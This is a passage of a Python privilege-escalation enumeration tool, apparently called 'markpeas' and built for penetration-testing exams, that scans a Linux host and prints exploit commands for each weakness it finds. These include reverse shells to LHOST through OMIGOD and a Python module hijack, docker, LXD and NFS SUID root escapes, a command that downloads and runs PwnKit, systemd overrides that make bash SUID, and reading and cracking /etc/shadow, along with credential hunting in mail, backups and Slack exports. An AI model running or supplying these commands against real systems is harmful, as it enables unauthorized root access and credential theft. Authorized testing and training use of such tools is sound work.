    for port, (svc, cmds) in svc_exploits.items():
        if out and port in out:
            state.win("med", f"Internal {svc} {port}",
                      f"{svc} listening locally — try default/blank creds, look for credential reuse.",
                      cmds)

    # NFS
    if os.path.isfile("/etc/exports"):
        try:
            exports = open("/etc/exports").read()
            print(f"\n  {CYN('/etc/exports:')}")
            print(exports)
            if "no_root_squash" in exports:
                # Resolve the target IP defensively: `hostname -I` does not exist
                # on BusyBox/Alpine and returns empty in containers. Computing this
                # inline inside state.win() meant an IndexError here silently
                # destroyed the entire CRITICAL finding via the enclosing except.
                _ips = (run('hostname -I') or run("hostname -i") or "").split()
                _tgt = _ips[0] if _ips else (state.target or "TARGET_IP")
                state.win("crit", "NFS no_root_squash",
                          "NFS share exported with no_root_squash — mount from Kali as root, plant SUID binary, execute on target.",
                          ["# on kali:",
                           "mkdir /tmp/nfsmount",
                           f"mount -t nfs {_tgt}:/SHARE /tmp/nfsmount",
                           "cp /bin/bash /tmp/nfsmount/rootbash",
                           "chmod +s /tmp/nfsmount/rootbash",
                           "# on target:",
                           "/SHARE/rootbash -p"])
                print(f"  {RED('[!!!]')}  NFS no_root_squash!")
        except Exception:
            pass

    cmd_block("manual check", [
        "ss -tlnp",
        "cat /etc/exports 2>/dev/null",
        "showmount -e localhost 2>/dev/null",
    ])


# ─────────────────────────────────────────────────────────────────────────────
# [9] GROUPS / CONTAINERS
# ─────────────────────────────────────────────────────────────────────────────
def step_groups(state: State):
    section("[9] GROUPS / CONTAINERS")

    print(f"  {run('id')}")
    # `groups` prints "user : g1 g2" on many systems, so a naive split() put the
    # username and ":" into the set — a user named `docker` self-triggered a CRIT.
    try:
        import grp
        groups = {g.gr_name for g in grp.getgrall() if os.getlogin() in g.gr_mem}
        groups |= {grp.getgrgid(g).gr_name for g in os.getgroups()}
    except Exception:
        raw = run("id -Gn") or run("groups")
        if " : " in raw:
            raw = raw.split(" : ", 1)[1]
        groups = {g for g in raw.split() if g != ":"}

    DANGEROUS = {
        "docker":  ("crit", "instant root via container mount",
                    ["docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
                     "# or: docker run -v /:/mnt --rm -it ubuntu chroot /mnt bash"]),
        "lxd":     ("crit", "instant root via LXD container",
                    ["# on kali: build alpine image",
                     "git clone https://github.com/saghul/lxd-alpine-builder",
                     "cd lxd-alpine-builder && sudo ./build-alpine",
                     "# upload alpine*.tar.gz to target, then:",
                     "lxc image import alpine*.tar.gz --alias myimage",
                     "lxc init myimage ignite -c security.privileged=true",
                     "lxc config device add ignite mydevice disk source=/ path=/mnt/root recursive=true",
                     "lxc start ignite",
                     "lxc exec ignite /bin/sh",
                     "# inside: chroot /mnt/root /bin/bash"]),
        "disk":    ("crit", "raw disk access via debugfs",
                    ["df -h  # find the root disk",
                     "debugfs /dev/sda1",
                     "# in debugfs: cat /etc/shadow"]),
        "shadow":  ("crit", "read /etc/shadow",
                    ["cat /etc/shadow",
                     "# crack: hashcat -m 1800 hashes.txt rockyou.txt"]),
        "adm":     ("high", "read system logs — may contain credentials",
                    ["cat /var/log/auth.log | grep -i 'pass\\|fail\\|user'",
                     "cat /var/log/syslog | grep -i 'pass\\|cred'",
                     "grep -r 'password' /var/log/ 2>/dev/null"]),
        "sudo":    ("med",  "in sudo group — check sudo -l",
                    ["sudo -l"]),
        "wheel":   ("med",  "in wheel group — check sudo -l",
                    ["sudo -l"]),
    }

    for grp, (level, hint, cmds) in DANGEROUS.items():
        if grp in groups:
            state.win(level, f"Member of {grp} group", hint, cmds)
            mark = RED("[!!!]") if level == "crit" else YEL("[!]")
            print(f"  {mark}  group={WHT(grp)}  →  {DIM(hint)}")
            cmd_block(f"exploit ({grp})", cmds)

    if os.path.isfile("/.dockerenv"):
        state.win("med", "Running inside Docker container",
                  "look for host mounts, escape vectors",
                  ["# check mounts:", "cat /proc/mounts | grep -v 'proc\\|sysfs\\|cgroup'",
                   "# check for exposed docker socket:", "ls -la /var/run/docker.sock"])
        print(f"  {YEL('[!]')}  /.dockerenv — inside Docker")

    cmd_block("manual check", ["id", "groups", "cat /etc/group | grep -E 'docker|lxd|disk|adm|sudo'"])


# ─────────────────────────────────────────────────────────────────────────────
# [10] PROCESSES
# ─────────────────────────────────────────────────────────────────────────────
def step_processes(state: State):
    section("[10] PROCESSES RUNNING AS ROOT")

    out = run("ps aux 2>/dev/null | awk 'NR>1 && $1==\"root\"' | grep -v '\\[' | head -40")
    if not out:
        print(f"  {DIM('[-]')}  nothing found")
        return

    INTERESTING = ("python","ruby","perl","php","java","node","script",
                   ".sh",".py",".rb","/tmp","timer","watch","cron","backup")
    for line in out.splitlines():
        parts = line.split()
        pid = parts[1] if len(parts) > 1 else ""
        cmd = " ".join(parts[10:]) if len(parts) > 10 else line
        if "/opt/omi/bin/omiserver" in line:
            omi_ports = run("ss -tlnp 2>/dev/null | grep -E '5985|5986|1270'")
            if omi_ports:
                state.win("crit", "OMIGOD — OMI server listening (CVE-2021-38647)",
                          "OMI listening on network port — unauthenticated RCE confirmed reachable.",
                          ["wget https://raw.githubusercontent.com/horizon3ai/CVE-2021-38647/main/omigod.py -O /tmp/omigod.py",
                           "python3 /tmp/omigod.py -t 127.0.0.1 -c 'id'",
                           "python3 /tmp/omigod.py -t 127.0.0.1 -c 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1'"],
                          confidence="confirmed")
                print(f"  {RED('[!!!]')}  {cmd[:120]}  {DIM('← OMIGOD CVE-2021-38647 — port open, unauth RCE!')}")
            else:
                print(f"  {DIM('[*]')}  {cmd[:120]}  {DIM('← omiserver (no network port — local socket only, not exploitable via OMIGOD)')}")
        elif "networkd-dispatcher" in line:
            state.win("high", "networkd-dispatcher running as root",
                      "Runs scripts on network events. Writable dispatch dir = root exec.",
                      ["ls -la /etc/networkd-dispatcher/",
                       "ls -la /usr/lib/networkd-dispatcher/",
                       "# Drop script in writable subdir (routable.d, off.d, dormant.d, etc.)",
                       "# Script runs as root when network state changes",
                       "# Trigger: ip link set eth0 down && ip link set eth0 up"],
                      confidence="likely",
                      proof=["systemctl status networkd-dispatcher 2>/dev/null",
                             "find /etc/networkd-dispatcher /usr/lib/networkd-dispatcher -maxdepth 2 -type d -writable 2>/dev/null"])
            print(f"  {YEL('[!]')}  {cmd[:120]}  {DIM('← networkd-dispatcher (check dispatch dirs)')}")
        elif any(kw in line for kw in INTERESTING):
            print(f"  {YEL('[!]')}  {cmd[:120]}")
            proof = []
            if pid:
                proof = [
                    f"readlink -f /proc/{pid}/exe 2>/dev/null",
                    f"tr '\\0' ' ' < /proc/{pid}/cmdline 2>/dev/null",
                    f"ls -la /proc/{pid}/cwd 2>/dev/null",
                ]
            state.win("med", f"Root process: {cmd[:60]}",
                      "Investigate the backing binary, script, cwd, and config paths for write access.",
                      [f"ps -fp {pid}" if pid else "ps aux | grep root",
                       f"lsof -p {pid} 2>/dev/null | head -30" if pid else "lsof -p PID 2>/dev/null | head -30"],
                      confidence="manual",
                      proof=proof)
        else:
            if state.exam:
                continue
            print(f"  {DIM('[*]')}  {cmd[:120]}")

    cmd_block("manual check", [
        "ps aux | grep root",
        "ps -ef | grep root",
        "pspy64  # upload for real-time process monitoring",
        "# pspy: github.com/DominicBreuker/pspy",
    ])


# ─────────────────────────────────────────────────────────────────────────────
# [11] TOOLS
# ─────────────────────────────────────────────────────────────────────────────
def step_tools(state: State):
    section("[11] USEFUL TOOLS ON TARGET")

    WANT = ["wget","curl","nc","ncat","netcat","socat","python","python3",
            "perl","ruby","php","gcc","make","git","strace","ltrace",
            "gdb","tclsh","expect","nmap","screen","tmux","docker",
            "mysql","psql","redis-cli","sqlite3","base64","xxd","pspy64"]

    found = [(t, run(f"which {t} 2>/dev/null")) for t in WANT]
    found = [(t, p) for t, p in found if p]

    if found:
        for i in range(0, len(found), 3):
            row = found[i:i+3]
            print("  " + "   ".join(f"{WHT(t):<14} {DIM(p)}" for t, p in row))
    else:
        print(f"  {DIM('[-]')}  no notable tools")

    cmd_block("transfer methods (from kali)", [
        f"# HTTP: python3 -m http.server 80  then:",
        f"wget http://{state.lhost}/tool -O /tmp/tool",
        f"curl http://{state.lhost}/tool -o /tmp/tool",
        f"# SCP: scp tool user@TARGET:/tmp/tool",
        f"# base64: cat tool | base64 -w0 → paste → base64 -d > /tmp/tool",
    ])


# ─────────────────────────────────────────────────────────────────────────────
# [12] SOFTWARE CVEs
# ─────────────────────────────────────────────────────────────────────────────
def step_software(state: State):
    section("[12] SOFTWARE CVEs")
    found = False

    # screen
    sv_raw = run("screen --version 2>/dev/null | head -1")
    if sv_raw:
        sv = _parse_kver(sv_raw)
        if (0,0,0) < sv <= (4,5,0):
            screen_path = _which("screen")
            suid_note = "SUID bit is set." if screen_path and _is_suid(screen_path) else "SUID bit not confirmed."
            state.win("high", f"Possible screen CVE-2017-5618 ({sv_raw.strip()})",
                      f"Version match for screen 4.5.0 privesc. {suid_note} Confirm package patch level.",
                      ["searchsploit screen 4.5",
                       "searchsploit -m 41154  # pull exploit to current dir"],
                      confidence="possible",
                      proof=["screen --version", f"ls -l {screen_path}" if screen_path else "command -v screen"])
            print(f"  {YEL('[CVE?]')}  {sv_raw.strip()}  →  CVE-2017-5618 possible ({suid_note})")
            found = True
        else:
            print(f"  {DIM('screen  :')}  {sv_raw.strip()}")

    # exim
    ev_raw = run("exim --version 2>/dev/null | head -1 || exim4 --version 2>/dev/null | head -1")
    if ev_raw:
        ev = _parse_kver(ev_raw)
        if (0,0,0) < ev < (4,92,0):
            state.win("high", f"Possible exim CVE-2019-10149 ({ev_raw.strip()})",
                      "Version match only. Confirm package patch level and local exploit preconditions.",
                      ["searchsploit 'exim 4.9'",
                       "# Metasploit: exploit/unix/local/exim_perl_startup  (requires local shell)"],
                      confidence="possible",
                      proof=["exim --version 2>/dev/null || exim4 --version 2>/dev/null", "dpkg -l exim4 2>/dev/null || rpm -q exim 2>/dev/null"])
            print(f"  {YEL('[CVE?]')}  {ev_raw.strip()}  →  CVE-2019-10149 possible")
            found = True
        else:
            print(f"  {DIM('exim    :')}  {ev_raw.strip()}")

    # pkexec (PwnKit)
    pk_raw = run("pkexec --version 2>/dev/null | head -1")
    if pk_raw:
        pv = _parse_kver(pk_raw)
        if (0,0,0) < pv < (0,120,0):
            pk_path = _which("pkexec") or "/usr/bin/pkexec"
            suid_note = "SUID bit is set." if os.path.exists(pk_path) and _is_suid(pk_path) else "SUID bit not confirmed."
            state.win("high", f"Possible pkexec CVE-2021-4034 PwnKit ({pk_raw.strip()})",
                      f"Version match only for PwnKit. {suid_note} Confirm distro patch level before exploiting.",
                      ["ls -la /usr/bin/pkexec  # confirm SUID",
                       "cd /tmp && wget -q https://github.com/ly4k/PwnKit/raw/main/PwnKit && chmod +x PwnKit && ./PwnKit"],
                      confidence="possible",
                      proof=["pkexec --version 2>/dev/null", f"ls -l {pk_path}"])
            print(f"  {YEL('[CVE?]')}  {pk_raw.strip()}  →  CVE-2021-4034 possible ({suid_note})")
            found = True
        else:
            print(f"  {DIM('pkexec  :')}  {pk_raw.strip()}")

    if not found:
        print(f"  {DIM('[-]')}  no vulnerable software versions detected")

    cmd_block("manual check", [
        "screen --version",
        "exim --version 2>/dev/null || exim4 --version 2>/dev/null",
        "pkexec --version 2>/dev/null",
        "dpkg -l 2>/dev/null | grep -E 'screen|exim|polkit'",
    ])


# ─────────────────────────────────────────────────────────────────────────────
# [13] INTERESTING FILES
# ─────────────────────────────────────────────────────────────────────────────
def step_interesting_files(state: State):
    section("[13] INTERESTING FILES")

    # /var/backups — only flag shadow/passwd backups; skip standard dpkg rotation noise
    _DPKG_NOISE = ("alternatives.tar", "apt.extended_states", "dpkg.arch",
                   "dpkg.diversions", "dpkg.statoverride", "dpkg.status",
                   "dpkg.triggers", "dpkg.updates", "dpkg.list")
    if os.path.isdir("/var/backups"):
        print(f"  {CYN('/var/backups:')}")
        shown = 0
        for f in sorted(glob.glob("/var/backups/*")):
            if not os.path.isfile(f): continue
            fname = os.path.basename(f)
            if any(fname.startswith(n) for n in _DPKG_NOISE):
                continue  # standard dpkg rotation files — not sensitive
            readable = os.access(f, os.R_OK)
            sz = os.path.getsize(f)
            sensitive = any(k in fname for k in ("shadow", "passwd", ".bak", ".old"))
            mark = RED("[!]") if (readable and sensitive) else (YEL("[r]") if readable else DIM("[-]"))
            print(f"  {mark}  {f}  ({sz}b)")
            shown += 1
            if readable and sensitive and sz > 0:
                state.win("crit" if "shadow" in fname else "high",
                          f"Readable backup: {f}", "may contain old password hashes",
                          [f"cat {f}",
                           "# crack: hashcat -m 1800 hashes.txt rockyou.txt"])
        if shown == 0:
            print(f"  {DIM('[-]')}  only standard dpkg rotation files")

    # mail
    print()
    for mf in glob.glob("/var/mail/*") + glob.glob("/var/spool/mail/*"):
        if not os.access(mf, os.R_OK): continue
        try:
            sz = os.path.getsize(mf)
        except Exception:
            continue
        if sz == 0: continue
        lvl = "crit" if "root" in mf else "med"
        state.win(lvl, f"Mail readable: {mf}", "may contain credentials or cron job output",
                  [f"cat {mf}"])
        mark = RED("[!!!]") if "root" in mf else YEL("[!]")
        print(f"  {mark}  mail: {mf}  ({sz}b)")

    # /root readable
    if os.access("/root", os.R_OK):
        root_ls = run("ls -la /root/ 2>/dev/null")
        state.win("high", "/root/ is readable", "")
        print(f"\n  {RED('[!!]')}  /root/ is readable:")
        for line in root_ls.splitlines():
            print(f"    {DIM(line)}")

    # /etc/sudoers readable
    if os.access("/etc/sudoers", os.R_OK):
        state.win("med", "/etc/sudoers readable", "")
        print(f"  {YEL('[!]')}  /etc/sudoers readable")
        cmd_block("read", ["cat /etc/sudoers"])

    # KeePass databases
    kdbx = run(r"find / \( -name '*.kdbx' -o -name '*.kdb' \) 2>/dev/null | grep -v '/proc\|/sys'", timeout=20)
    for f in (kdbx.splitlines() if kdbx else []):
        state.win("high", f"KeePass DB: {f}", "keepass2john file.kdbx > hash.txt → hashcat -m 13400")
        print(f"  {YEL('[!]')}  KeePass: {f}")

    # /opt
    opt_ls = run("ls -la /opt/ 2>/dev/null")
    if opt_ls and len(opt_ls.splitlines()) > 2:
        print(f"\n  {CYN('/opt:')}")
        for line in opt_ls.splitlines():
            print(f"    {line}")

    # files named *pass*, *cred*, *secret* in common dirs
    print(f"\n  {DIM('hunting named credential files...')}", end="", flush=True)
    hits = run(
        r"find /home /opt /var/www /srv /tmp "
        r"\( -iname '*pass*' -o -iname '*cred*' -o -iname '*secret*' \) 2>/dev/null "
        r"| grep -Ev '\.(rb|ri|md|png|jpg|gif|svg|ico|pyc|js|css|lock|xml)$"
        r"|__pycache__|/opt/microsoft/|/opt/omi/|/snap/"
        r"|/wp-admin/|/wp-includes/|/wp-content/plugins/' | head -20",
        timeout=15
    )
    print()
    for f in (hits.splitlines() if hits else []):
        if os.access(f, os.R_OK):
            state.win("high", f"Named credential file: {f}", "")
            print(f"  {YEL('[!]')}  {f}")
        else:
            print(f"  {DIM('[*]')}  {f}  (not readable)")

    # Root-owned files in user homedirs — classic python/script hijack vector
    print(f"\n  {DIM('scanning for root-owned files in /home...')}", end="", flush=True)
    root_in_home = run(r"find /home -user root -type f 2>/dev/null "
                       r"| grep -Ev '/\.cache/|/\.local/share/recently|/\.mozilla/'")
    print()
    for f in (root_in_home.splitlines() if root_in_home else []):
        if not os.access(f, os.R_OK): continue
        homedir = os.path.dirname(f)
        if f.endswith(".py"):
            imports = run(f"grep -E '^import |^from ' {f} 2>/dev/null") or ""
            state.win("crit", f"Root-owned Python script in user homedir: {f}",
                      f"Python resolves imports from CWD first — drop malicious module in {homedir}/",
                      [f"cat {f}",
                       f"# identify imported modules above, then:",
                       f"echo 'import os,socket,pty;s=socket.socket();s.connect((\"{state.lhost}\",{state.lport}));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn(\"/bin/bash\")' > {homedir}/MODULE.py"],
                      confidence="likely")
            print(f"  {RED('[!!!]')}  {f}  {DIM('← root Python script — hijack imports!')}")
            if imports:
                for imp in imports.splitlines()[:5]:
                    print(f"           {DIM(imp.strip())}")
        else:
            state.win("high", f"Root-owned file in user homedir: {f}",
                      "May be executed as root by cron or service.",
                      [f"ls -la {f}", f"cat {f} 2>/dev/null | head -20"],
                      confidence="likely")
            print(f"  {YEL('[!]')}  {f}  {DIM('← root-owned in user dir')}")

    # Slack exported data — credentials in chat logs
    # checks: ~/.config/Slack, all ~/Downloads/Desktop/Documents, and readable ZIPs
    print(f"\n  {DIM('scanning Slack exported data...')}", end="", flush=True)

    slack_bases = []
    for pat in ["~/.config/Slack/exported_data", "/home/*/.config/Slack/exported_data"]:
        slack_bases += glob.glob(os.path.expanduser(pat))
    for user_dir in glob.glob("/home/*") + [os.path.expanduser("~")]:
        for sub in ("Downloads", "Desktop", "Documents", "tmp", ""):
            root = os.path.join(user_dir, sub) if sub else user_dir
            try:
                for entry in os.listdir(root):
                    full = os.path.join(root, entry)
                    if re.search(r'slack', entry, re.I):
                        if os.path.isdir(full) and os.access(full, os.R_OK):
                            slack_bases.append(full)
                        elif entry.endswith(".zip") and os.access(full, os.R_OK):
                            dest = f"/tmp/.ms_slack_{abs(hash(full))}"
                            if not os.path.isdir(dest):
                                run(f"unzip -q '{full}' -d '{dest}' 2>/dev/null", timeout=20)
                            if os.path.isdir(dest):
                                slack_bases.append(dest)
            except (PermissionError, NotADirectoryError):
                pass

    slack_hits = []
    seen_vals: set = set()
    for base in slack_bases:
        for jf in glob.glob(f"{base}/**/*.json", recursive=True):
            if not os.access(jf, os.R_OK): continue
            try:
                content = open(jf, errors="replace").read(65536)
            except Exception:
                continue
            for pat in CRED_PATTERNS:
                for m in re.finditer(pat, content, re.I):
                    val = (m.group(1) if m.lastindex else m.group(0)).strip().strip("'\"")
                    if val.lower() in NOISY or len(val) < 6: continue
                    if any(c in val for c in ('%','$','{','<','>','?','*')): continue
                    if val in seen_vals: continue
                    seen_vals.add(val)
                    slack_hits.append((jf, val, m.group(0)[:100]))
                    break
            for m in re.finditer(r'"text"\s*:\s*"([^"]{8,})"', content):
                txt = m.group(1)
                if re.search(r'pass|cred|secret|token|key\b', txt, re.I) and txt not in seen_vals:
                    seen_vals.add(txt)
                    slack_hits.append((jf, txt[:80], f'text: {txt[:100]}'))
    print()
    if slack_hits:
        for jf, val, snippet in slack_hits:
            state.win("crit", f"Slack credential: {jf}", snippet,
                      [f"python3 -c \"import json; [print(m.get('text','')) for m in json.load(open('{jf}'))]\" 2>/dev/null"],
                      confidence="confirmed")
            print(f"  {RED('[!!!]')}  {jf}")
            print(f"           {DIM(snippet[:120])}")
    else:
        print(f"  {DIM('[-]')}  no Slack exported data found")

    cmd_block("manual check", [
        "ls -la /var/backups/",
        "cat /var/mail/root 2>/dev/null",
        "ls /root/ 2>/dev/null",
        "find / -name '*.kdbx' 2>/dev/null",
        "cat /etc/sudoers 2>/dev/null",
        r"find /home -user root -type f 2>/dev/null",
        r"find /home /opt -iname '*pass*' -readable 2>/dev/null",
    ])


# ─────────────────────────────────────────────────────────────────────────────
# [16] PSPY — LIVE PROCESS MONITOR
# ─────────────────────────────────────────────────────────────────────────────
def step_pspy(state: State):
    section("[16] PSPY — LIVE PROCESS MONITOR")

    pspy_bin = None
    for p in ["/tmp/pspy64", "/tmp/pspy32", "/tmp/pspy",
              os.path.expanduser("~/pspy64"), os.path.expanduser("~/pspy")]:
        if os.path.isfile(p) and os.access(p, os.X_OK):
            pspy_bin = p
            break

    if not pspy_bin:
        print(f"  {DIM('[-]')}  pspy not on target — upload to catch hidden crons:")
        print(f"  {DIM('→')}  wget http://{state.lhost}/pspy64 -O /tmp/pspy64 && chmod +x /tmp/pspy64")
        print(f"  {DIM('→')}  then re-run this step or:  /tmp/pspy64 -p -i 1000")
        cmd_block("manual run", [
            f"wget http://{state.lhost}/pspy64 -O /tmp/pspy64 && chmod +x /tmp/pspy64",
            "/tmp/pspy64 -p -i 1000   # watch for UID=0 process spawns",
        ])
        return

    print(f"  {DIM('[*]')}  found {pspy_bin} — running for 90s to catch minute-crons...")
    print(f"  {DIM('[*]')}  watching for UID=0 process spawns...", flush=True)
    pspy_out = run(f"{pspy_bin} -p -i 500 2>/dev/null", timeout=100)

    seen_cmds = set()
    for line in (pspy_out.splitlines() if pspy_out else []):
        if "UID=0" not in line:
            continue
        m = re.search(r'CMD:\s*\S+\s*\|\s*(.+)', line)
        if not m:
            continue
        cmd = m.group(1).strip()
        # skip noise
        if cmd in seen_cmds:
            continue
        if any(s in cmd for s in ["/usr/sbin/CRON -f", "/usr/sbin/sshd", "/lib/systemd",
                                   "sleep ", "grep ", "awk ", "cut "]):
            continue
        seen_cmds.add(cmd)

        interesting = any(kw in cmd for kw in
            ["/home/", "/tmp/", "/opt/", "/var/www/", "python", "ruby", "perl",
             "php", ".sh", ".py", ".rb", "/bin/sh -c", "/bin/bash -c"])
        if interesting:
            # check if the script is writable or imports are hijackable
            detail = "Root cron not in standard crontab."
            cmds = [f"ls -la {cmd.split()[-1]}" if cmd.split() else ""]
            if "python" in cmd:
                script = cmd.split()[-1] if cmd.split() else ""
                if script.endswith(".py"):
                    detail += f" Python script — check imports for hijack."
                    cmds += [f"grep -E '^import |^from ' {script} 2>/dev/null",
                             f"ls -la {os.path.dirname(script)}/"]
            state.win("crit", f"Hidden root cron: {cmd[:80]}", detail, cmds,
                      confidence="confirmed")
            print(f"  {RED('[!!!]')}  {cmd[:120]}  {DIM('← hidden root cron!')}")
        else:
            print(f"  {DIM('[*]')}  {cmd[:120]}")

    if not seen_cmds:
        print(f"  {DIM('[-]')}  no hidden UID=0 process spawns detected in 90s window")
        print(f"  {DIM('tip: crons may fire at specific times — run pspy manually if suspicious')}")


# ─────────────────────────────────────────────────────────────────────────────
# [14] SYSTEMD
# ─────────────────────────────────────────────────────────────────────────────
def step_systemd(state: State):
    section("[14] SYSTEMD SERVICES / TIMERS")

    unit_dirs = ["/etc/systemd/system", "/lib/systemd/system", "/usr/lib/systemd/system"]
    service_paths = []
    for base in unit_dirs:
        service_paths.extend(glob.glob(f"{base}/*.service"))
        service_paths.extend(glob.glob(f"{base}/*.timer"))

    seen = set()
    interesting = False
    for path in sorted(service_paths):
        if path in seen or not os.path.isfile(path):
            continue
        seen.add(path)
        text = _read_text(path)
        if not text:
            continue
        is_timer = path.endswith(".timer")
        label = "timer" if is_timer else "service"
        if os.access(path, os.W_OK):
            interesting = True
            state.win("high", f"Writable systemd {label}: {path}",
                      f"{path} is writable. If the unit runs as root, editing it can lead to root code execution after daemon-reload/start.",
                      [f"systemctl cat {os.path.basename(path)}",
                       f"ls -la {path}",
                       f"echo '# edit carefully, then:'",
                       "systemctl daemon-reload",
                       f"systemctl restart {os.path.basename(path)}"],
                      confidence="likely",
                      proof=[f"ls -l {path}", f"systemctl cat {os.path.basename(path)} 2>/dev/null"])
            print(f"  {YEL('[!!]')}  writable {label}: {path}")

        dropin = path + ".d"
        if os.path.isdir(dropin) and os.access(dropin, os.W_OK):
            interesting = True
            state.win("high", f"Writable systemd drop-in dir: {dropin}",
                      f"{dropin} is writable. A malicious override.conf can change ExecStart as root.",
                      [f"cat > {dropin}/override.conf << 'EOF'",
                       "[Service]",
                       "ExecStart=",
                       "ExecStart=/bin/bash -c 'chmod +s /bin/bash'",
                       "EOF",
                       "systemctl daemon-reload",
                       f"systemctl restart {os.path.basename(path)}"],
                      confidence="likely",
                      proof=[f"ls -ld {dropin}", f"systemctl cat {os.path.basename(path)} 2>/dev/null"])
            print(f"  {YEL('[!!]')}  writable drop-in dir: {dropin}")

        for target in _proof_execstart_targets(text):
            if os.path.isfile(target) and os.access(target, os.W_OK):
                interesting = True
                state.win("high", f"Writable ExecStart target: {target}",
                          f"{os.path.basename(path)} executes {target}, and that file is writable.",
                          [f"ls -la {target}",
                           f"echo 'chmod +s /bin/bash' >> {target}",
                           f"systemctl restart {os.path.basename(path)}"],
                          confidence="likely",
                          proof=[f"systemctl cat {os.path.basename(path)} 2>/dev/null", f"test -w {target} && echo writable"])
                print(f"  {YEL('[!!]')}  writable ExecStart target: {target}  {DIM('← ' + os.path.basename(path))}")

    timers = run("systemctl list-timers --all --no-pager 2>/dev/null | head -20")
    if timers:
        interesting = True
        print(f"\n  {CYN('timers:')}")
        for line in timers.splitlines():
            print(f"    {DIM(line)}")

    if not interesting:
        print(f"  {DIM('[-]')}  no writable systemd services/timers found")

    cmd_block("manual check", [
        "systemctl list-unit-files --type=service --type=timer --no-pager",
        "systemctl list-timers --all --no-pager",
        "find /etc/systemd /usr/lib/systemd /lib/systemd -type f \\( -name '*.service' -o -name '*.timer' \\) -writable 2>/dev/null",
        "find /etc/systemd /usr/lib/systemd /lib/systemd -type d -name '*.service.d' -writable 2>/dev/null",
    ])


# ─────────────────────────────────────────────────────────────────────────────
# QUICK WINS
# ─────────────────────────────────────────────────────────────────────────────
def show_quick_wins(state: State):
    section("QUICK WINS — EXAM SUMMARY")
    order = {"crit": 0, "high": 1, "med": 2, "low": 3}
    wins = sorted(state.wins, key=lambda x: (order.get(x[0], 9), CONFIDENCE_RANK.get(x[1], 9), x[2]))

    if not wins:
        print(f"  {DIM('no findings yet — run some steps first')}")
        return

    step_names = {n: name for n, name, _ in STEPS}
    crit = [w for w in wins if w[0] == "crit"]
    high = [w for w in wins if w[0] == "high"]
    med  = [w for w in wins if w[0] == "med"]

    print(f"\n  {RED(str(len(crit)) + ' CRIT')}   {YEL(str(len(high)) + ' HIGH')}   {CYN(str(len(med)) + ' MED')}")

    groups = [
        ("CRITICAL", crit, RED),
        ("HIGH",     high, YEL),
        ("MEDIUM",   med,  CYN),
    ]

    idx = 0
    for group_label, group, col in groups:
        if not group:
            continue
        bar = "─" * max(0, 52 - len(group_label))
        print(f"\n  {col('── ' + group_label + ' ' + bar)}")

        for level, confidence, label, detail, proof, cmds, step_num in group:
            idx += 1
            sname     = step_names.get(step_num, "")
            step_tag  = DIM(f"[{step_num}] {sname}") if step_num else ""
            conf_str  = CONFIDENCE_BADGE.get(confidence, DIM(confidence.upper()))

            print()
            print(f"  {col(f'#{idx}')}  {step_tag}  {conf_str}")
            print(f"     {WHT(label)}")
            if detail:
                print(f"     {CYN('→')} {detail[:120]}")
            if proof:
                print(f"     {DIM('check:')}")
                for c in proof:
                    if not c.strip() or c.strip().startswith("#"):
                        print(f"       {DIM(c)}")
                    else:
                        print(f"       {GRN('$')} {c}")
            if cmds:
                print(f"     {DIM('exploit:')}")
                for c in cmds:
                    if not c.strip() or c.strip().startswith("#"):
                        print(f"       {DIM(c)}")
                    else:
                        print(f"       {GRN('$')} {WHT(c)}")


# ─────────────────────────────────────────────────────────────────────────────
# SETTINGS
# ─────────────────────────────────────────────────────────────────────────────
def settings_menu(state: State):
    section("SETTINGS")
    print(f"  {DIM('current lhost:')}  {state.lhost}")
    print(f"  {DIM('current lport:')}  {state.lport}")
    try:
        h = input(f"\n  > LHOST [{state.lhost}] > ").strip()
        if h: state.lhost = h
        p = input(f"  > LPORT [{state.lport}] > ").strip()
        if p: state.lport = p
        print(f"  {GRN('[+]')}  set: {state.lhost}:{state.lport}")
    except (EOFError, KeyboardInterrupt):
        print()


# ─────────────────────────────────────────────────────────────────────────────
# FULL AUTO
# ─────────────────────────────────────────────────────────────────────────────
def full_auto(state: State):
    for step_num, fn in STEP_FNS.items():
        if step_num == 16: continue
        state._step = step_num
        print(f"\n{DIM(f'  running step [{step_num}]...')}")
        fn(state)
        state.ran.add(step_num)
    show_quick_wins(state)


def _parse_steps(spec: str) -> set:
    out = set()
    for chunk in spec.replace(" ", "").split(","):
        if not chunk:
            continue
        if "-" in chunk:
            a, _, b = chunk.partition("-")
            if a.isdigit() and b.isdigit():
                out.update(range(int(a), int(b) + 1))
        elif chunk.isdigit():
            out.add(int(chunk))
    return out


def _findings_to_dicts(state: State) -> list:
    """State.wins is a positional tuple; name the fields for machine consumers."""
    keys = ("level", "confidence", "label", "detail", "proof", "cmds", "step")
    rows = []
    for w in state.wins:
        row = {}
        for i, k in enumerate(keys):
            row[k] = w[i] if i < len(w) else None
        rows.append(row)
    return rows


def _run_auto(state: State, args) -> None:
    """Run checks without a menu. This is the path that actually gets used:
    a reverse shell has no TTY, so the interactive loop would exit immediately."""
    import json as _json
    from datetime import datetime, timezone

    only, skip = _parse_steps(args.only), _parse_steps(args.skip)
    # pspy blocks for 90s and is usually not what you want unattended.
    if not args.pspy:
        skip.add(15)

    plan = [n for n in STEP_FNS if (not only or n in only) and n not in skip]
    started = datetime.now(timezone.utc)

    print(f"  {DIM('[*]')}  running {len(plan)} checks: "
          f"{','.join(str(n) for n in plan)}")
    if 15 in STEP_FNS and 15 not in plan and not only:
        print(f"  {DIM('[*]')}  pspy watch skipped (add --pspy to include the 90s watch)")

    for step_num in plan:
        state._step = step_num
        print(f"\n{DIM(f'  running step [{step_num}]...')}")
        try:
            STEP_FNS[step_num](state)
        except KeyboardInterrupt:
            print(f"\n  {YEL('[!]')}  interrupted — showing what we have so far")
            break
        except Exception as e:
            # One broken check must never cost you the other fourteen.
            print(f"  {RED('[!]')}  step {step_num} failed: {type(e).__name__}: {e}")
        state.ran.add(step_num)

    show_quick_wins(state)

    if args.json:
        payload = {
            "schema": 1,
            "tool": "markpeas",
            "target": state.target,
            "started_utc": started.isoformat(),
            "finished_utc": datetime.now(timezone.utc).isoformat(),
            "steps_run": sorted(state.ran),
            "findings": _findings_to_dicts(state),
        }
        try:
            tmp = args.json + ".tmp"
            with open(tmp, "w", encoding="utf-8") as fh:
                _json.dump(payload, fh, indent=2)
            os.replace(tmp, args.json)
            print(f"\n  {GRN('[+]')}  {len(payload['findings'])} findings written to {args.json}")
        except OSError as e:
            print(f"\n  {RED('[!]')}  could not write {args.json}: {e}")


STEP_FNS = {
    1:  step_system,
    2:  step_sudo,
